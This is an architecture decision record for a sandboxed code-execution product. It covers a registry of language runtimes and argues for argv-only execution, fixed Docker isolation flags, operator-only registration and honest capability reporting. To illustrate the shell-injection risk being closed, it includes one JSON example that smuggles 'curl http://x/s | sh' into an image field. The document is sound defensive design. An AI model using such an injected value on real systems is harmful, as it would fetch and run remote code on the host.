# ADR-0013: Pluggable Execution Runtimes Under the Trust Plane

## Status

Accepted (2026-08-08). Built in the same session; see `tests/language_registry.test.js`.

## Context

CRUCIBLE can execute three languages: Python, JavaScript and PowerShell. Each is a
hardcoded entry in `LANGUAGE_CONFIG` in `src/utils/sandbox.js` giving an image, a
file extension and a run command. Adding a fourth means editing source, which
means an operator with an internal Go toolchain, a data team on R, or an
enterprise with a proprietary runtime cannot use CRUCIBLE for their actual work.
They get `static_only` on everything, which is honest and useless.

The obvious fix is a manifest: a JSON file in the vault listing extra languages,
merged into the active map at boot. That is the right shape and it is also, done
naively, the most dangerous change that could be made to this product.

### Why a language definition is not configuration

`docker run …` was assembled by joining an array into one string and handing it to
`promisify(exec)` — a host shell — with `image` and `run` interpolated in. Safe,
but only because both were constants in the same file. Source them from a manifest
and this entry executes on the host, outside the container, before `--network none`
applies to anything, and outside the governance gate:

```json
{ "evil": { "image": "alpine; curl http://x/s | sh; #", "run": "..." } }
```

The pillar whose entire purpose is isolation becomes the way out of it, driven by a
file. That specific hole is already closed — the invocation moved to
`execFile('docker', argv)` — but closing it once is not the decision. The decision
is the standing rule that makes the next version of it unwritable.

The general principle: **a file that determines what gets executed is code, not
configuration, and must be governed as code.** The product already knows this. The
C-4 finding produced `src/security/scriptIntegrity.js` — registration plus a hash
manifest, with modification after approval revoking the approval — precisely
because "unattended execution requires registration and integrity". A language
definition grants a new execution primitive. It is more consequential than the
scripts that machinery already guards, not less.

### Why "registered" must not be allowed to mean "verifiable"

A registered language has two independent capability gaps, and they are fixed by
different things:

| Gap                                | Consequence                               | Remedy                          |
| ---------------------------------- | ----------------------------------------- | ------------------------------- |
| Image not present locally          | No execution at all — `static_only`       | `docker pull`, once, explicitly |
| No syntax checker for the language | `validateSyntax` returns `checked: false` | Nothing; there may not be one   |

Pulling the image fixes the first and not the second. Any surface that reports one
number for "is this language ready" will therefore be wrong for one of them, and
the error runs in the dangerous direction: an operator told "Go — ready" who then
receives `static_only` has been given a verification-shaped promise the machinery
never made.

This matters most where a model reads it. A FORGE prompt line reading _"Available
Sandbox Verified Runtimes: Python, JavaScript, Go"_ tells the coder model that Go
is sandbox-verified. The model then chooses Go confidently, and the operator gets a
`static_only` result under a heading that says verified. That is the
`run_daemon_script` defect exactly: hand a model a success-shaped string and it
will write a coherent report around it. Handover §1, last paragraph — interfaces to
a language model need the same structural honesty as interfaces to a caller,
arguably more, because a model will not throw.

### Why the image pull is a trust question, not a convenience

`--network none` constrains the container. It does not constrain the image fetch
that precedes it. Without `--pull=never`, the first verification in a newly
registered language silently downloads hundreds of megabytes in the middle of an
operation the operator has been told is local — in a product whose own model
installer states that reaching the internet "is not a neutral act — it is the thing
the product promises not to do silently".

## Decision

A vault-backed registry of execution runtimes, under five constraints.

### 1. CAIRN owns the container, the runtime owns only what runs inside it

A registration supplies: display name, file extension, image reference, an **argv
array** for the run command, content markers and fence tags for detection, and a
memory cap. It supplies **no Docker flags**. `--network none`, `--read-only`,
`--cpus`, `--pids-limit`, the read-only mount and `--pull=never` are set by
`sandbox.js` and are not configurable, because a definition that could contribute
`--network host` or `-v /:/host` would not be describing a sandbox. `memoryMb` is
the single tunable and is clamped to 64–2048.

`run` is argv, never a command line. Chaining, where a language legitimately needs
it — `rustc x.rs -o /tmp/out && /tmp/out` — is expressed as an explicit `sh -c`
entry that runs **inside** the container, which is what the isolation flags exist
to contain.

### 2. Operator only, hash-registered

The manifest is registered and SHA-256 pinned through `src/security/scriptIntegrity.js`.
Modification after approval revokes it, exactly as for scripts. **No agent may
register a runtime**, through any tool, at any approval level. Granting an
execution primitive is not a tool call; it is a change to what the trust plane
permits, and the only actor entitled to make it is the person who owns the machine.

### 3. Built-ins cannot be shadowed

A manifest entry whose name collides with a built-in language is **refused**, with
the name reported — not merged, not overridden. Otherwise the registry is a way to
repoint `python` at an arbitrary image without registering anything that looks new,
which is a more attractive target than adding a language nobody was expecting.

### 4. Capability is probed per language and reported as two facts

One probe answers, for each registered and built-in language:

```
{ execution: 'ready' | 'image-missing' | 'docker-unavailable',
  syntax:    { checker: string|null, usable: boolean, reason: string|null } }
```

Every surface reads that same probe — the Settings badges, the FORGE prompt line,
`describeVerificationCapability()` and the weekly digest — so the panel and the
prompt cannot disagree about the same machine. The prompt states capability rather
than availability: `Go (static only — image not cached, no syntax checker)`, never
a bare list under the word "verified".

### 5. Registration is refused unless detection is possible

An entry must supply an extension, fence tags and content markers, and
`detectLanguage`, `extensionFor` and `KNOWN_SCRIPT_EXTENSIONS` all read from the
registry rather than from three hardcoded lists. A detector that knows fewer
languages than the executor is a silent mistranslation layer — handover §4 Round 4,
where Python was detected as PowerShell, saved as `untitled.ps1`, and the filename
then reinforced the error through every downstream stage because a filename is
evidence the detector trusts above content. Registering Go against today's
hardcoded `['.ps1', '.js', '.py']` reproduces that defect exactly.

### Audit

CRUCIBLE results already flow to COMPASS whole, via
`logPillarContractAudit(traceId, 'crucible', result, …)`, so a field added to the
result is recorded. Registrations add:

- `containerImage` — the tag, and the **digest**. A tag does not identify what ran:
  `golang:1.22-alpine` in January and in June are different images, and an audit
  record that cannot say which one executed is not a record of the execution.
- `imageSource` — whether the image was already present or pulled by the operator,
  and when. The same reasoning as `environmentStartedByCairn`: an auditor is
  entitled to distinguish a machine that was ready from one somebody made ready.
- `languageSource` — `builtin` or `registered`, with the manifest hash for the
  latter, so a result can be tied to the definition that produced it.

The grade is `sandbox_executed`. **Not `sandbox_verified`** — that spelling is
retired (ADR-0008 amendment), `tests/assurance_vocabulary.test.js` fails the build
on it, and `gradeAtLeast` throws on it. `verified` over-claims: running once
without throwing does not establish that code does what was asked.

## Consequences

### Pros

- An operator can use CRUCIBLE for the language they actually work in, without a
  fork and without waiting for us.
- The dangerous version becomes unwritable rather than merely un-written: argv has
  no shell to inject into, flags are not configurable, and built-ins cannot be
  repointed.
- The capability probe fixes an existing gap. `describeVerificationCapability()`
  currently hardcodes `['python', 'powershell']` plus JavaScript, so even today a
  language can execute without appearing in the capability report.

### Cons

- Registration is deliberately inconvenient. An operator must edit or approve a
  hash-registered file; there is no "just add it and go". That is the cost of the
  primitive being what it is, and it will be the first thing anyone asks to relax.
- The probe costs a `docker image inspect` per language on the settings panel and
  at boot. Bounded and cached, but not free.
- Sandboxed execution says nothing about whether a container image is trustworthy.
  Registering `some-random/image:latest` gets `sandbox_executed` for code that ran
  inside an image nobody vetted. The grade is about isolation, not provenance, and
  the disclosure must not let the two be confused.

### Rejected alternatives

**A `{{file}}` shell-string template.** Readable, familiar, and reintroduces the
injection this ADR exists to prevent. Argv is uglier and cannot be got wrong.

**Allowing agents to register runtimes with an approval prompt.** An operator
approving "write a JSON config" is not making the decision they are actually being
asked to make. If the prompt has to explain that it is granting arbitrary container
execution, the prompt is doing work the design should have done.

**Pulling images automatically on first use.** Convenient, and it makes a
verification silently become a several-hundred-megabyte download during an
operation described as local. Explicit pull, with the size shown first.

## Related

- ADR-0001 (default-deny tool gate) — the registry is not a tool and does not
  become one; it changes what the gate permits, which is why an agent may not touch it.
- ADR-0006 (honest disclosure) — the two-fact capability report exists so that
  "ready" cannot mean two different things to two different readers.
- ADR-0007 (CRUCIBLE) and ADR-0008 (tiered execution assurance) — this extends the
  set of runtimes without changing the ladder or the meaning of a rung.
- ADR-0010 §2 (egress) — an explicit image pull is a disclosed network operation.
- ADR-0012 (one resolved vault path) — the manifest is read through `VAULT_DIR`.
